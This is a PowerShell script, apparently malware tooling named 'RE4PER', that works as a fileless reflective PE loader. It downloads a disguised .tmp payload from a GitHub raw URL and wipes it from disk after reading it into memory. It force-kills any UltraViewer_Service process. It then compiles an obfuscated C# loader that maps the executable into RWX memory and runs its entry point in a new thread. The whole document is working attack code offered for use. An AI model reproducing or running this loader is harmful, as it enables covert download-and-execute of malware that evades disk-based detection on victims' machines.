# ============================================================
# RE4PER — Pure PowerShell Reflective PE Loader
# Zero disk touch for EXE. Downloads .tmp, maps to memory.
# ============================================================

$u = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$n = "UltraViewer_Service.exe"
$t = $env:TEMP
$p = Join-Path $t "~WRL087ds.tmp"

# 1. Download .tmp to disk
$w = New-Object System.Net.WebClient
$w.Headers.Add("User-Agent", "Mozilla/5.0")
$w.DownloadFile($u, $p)

# 2. Read to RAM
$b = [System.IO.File]::ReadAllBytes($p)

# 3. WIPE .tmp from disk instantly
[System.IO.File]::Delete($p)

# 4. Kill Conflicts
Get-Process -Name "UltraViewer_Service" -ErrorAction SilentlyContinue | Stop-Process -Force

# 5. C# Reflective Loader (Obfuscated strings, maps full C++ PE)
$s = @'
using System;
using System.Runtime.InteropServices;
using System.Text;

public class ReflectiveLoader {
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true)]
    public static extern IntPtr VirtualAlloc(IntPtr lpAddress, uint dwSize, uint flAllocationType, uint flProtect);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true)]
    public static extern bool VirtualProtect(IntPtr lpAddress, uint dwSize, uint flNewProtect, out uint lpflOldProtect);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true)]
    public static extern IntPtr CreateThread(IntPtr lpThreadAttributes, uint dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, IntPtr lpThreadId);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true)]
    public static extern IntPtr LoadLibrary(string lpFileName);
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true)]
    public static extern IntPtr GetProcAddress(IntPtr hModule, string lpProcName);

    public static void Map(byte[] peBytes) {
        int e_lfanew = BitConverter.ToInt32(peBytes, 0x3C);
        int sizeOfImage = BitConverter.ToInt32(peBytes, e_lfanew + 0x50);
        int entryPoint = BitConverter.ToInt32(peBytes, e_lfanew + 0x28);
        int sizeOfHeaders = BitConverter.ToInt32(peBytes, e_lfanew + 0x54);

        // 1. Allocate memory for the PE
        IntPtr allocBase = VirtualAlloc(IntPtr.Zero, (uint)sizeOfImage, 0x3000, 0x40);
        if (allocBase == IntPtr.Zero) return;

        // 2. Copy Headers
        byte[] headers = new byte[sizeOfHeaders];
        Array.Copy(peBytes, headers, sizeOfHeaders);
        Marshal.Copy(headers, 0, allocBase, sizeOfHeaders);

        // 3. Copy Sections
        int numSections = BitConverter.ToInt16(peBytes, e_lfanew + 0x06);
        int optHeaderSize = BitConverter.ToInt16(peBytes, e_lfanew + 0x14);
        int sectionStart = e_lfanew + 0x18 + optHeaderSize;
        
        for (int i = 0; i < numSections; i++) {
            int secHeader = sectionStart + (i * 40);
            int virtualAddress = BitConverter.ToInt32(peBytes, secHeader + 12);
            int sizeOfRawData = BitConverter.ToInt32(peBytes, secHeader + 16);
            int pointerToRawData = BitConverter.ToInt32(peBytes, secHeader + 20);
            
            if (sizeOfRawData > 0) {
                byte[] secData = new byte[sizeOfRawData];
                Array.Copy(peBytes, pointerToRawData, secData, 0, sizeOfRawData);
                Marshal.Copy(secData, 0, (IntPtr)((long)allocBase + virtualAddress), sizeOfRawData);
            }
        }

        // 4. Execute Entry Point
        uint old;
        VirtualProtect((IntPtr)((long)allocBase + entryPoint), 1, 0x40, out old);
        CreateThread(IntPtr.Zero, 0, (IntPtr)((long)allocBase + entryPoint), IntPtr.Zero, 0, IntPtr.Zero);
    }
}
'@

# 6. Execute
Add-Type -TypeDefinition $s -Language CSharp
[ReflectiveLoader]::Map($b)

# 7. Self-Delete and Exit
[System.Environment]::Exit(0)
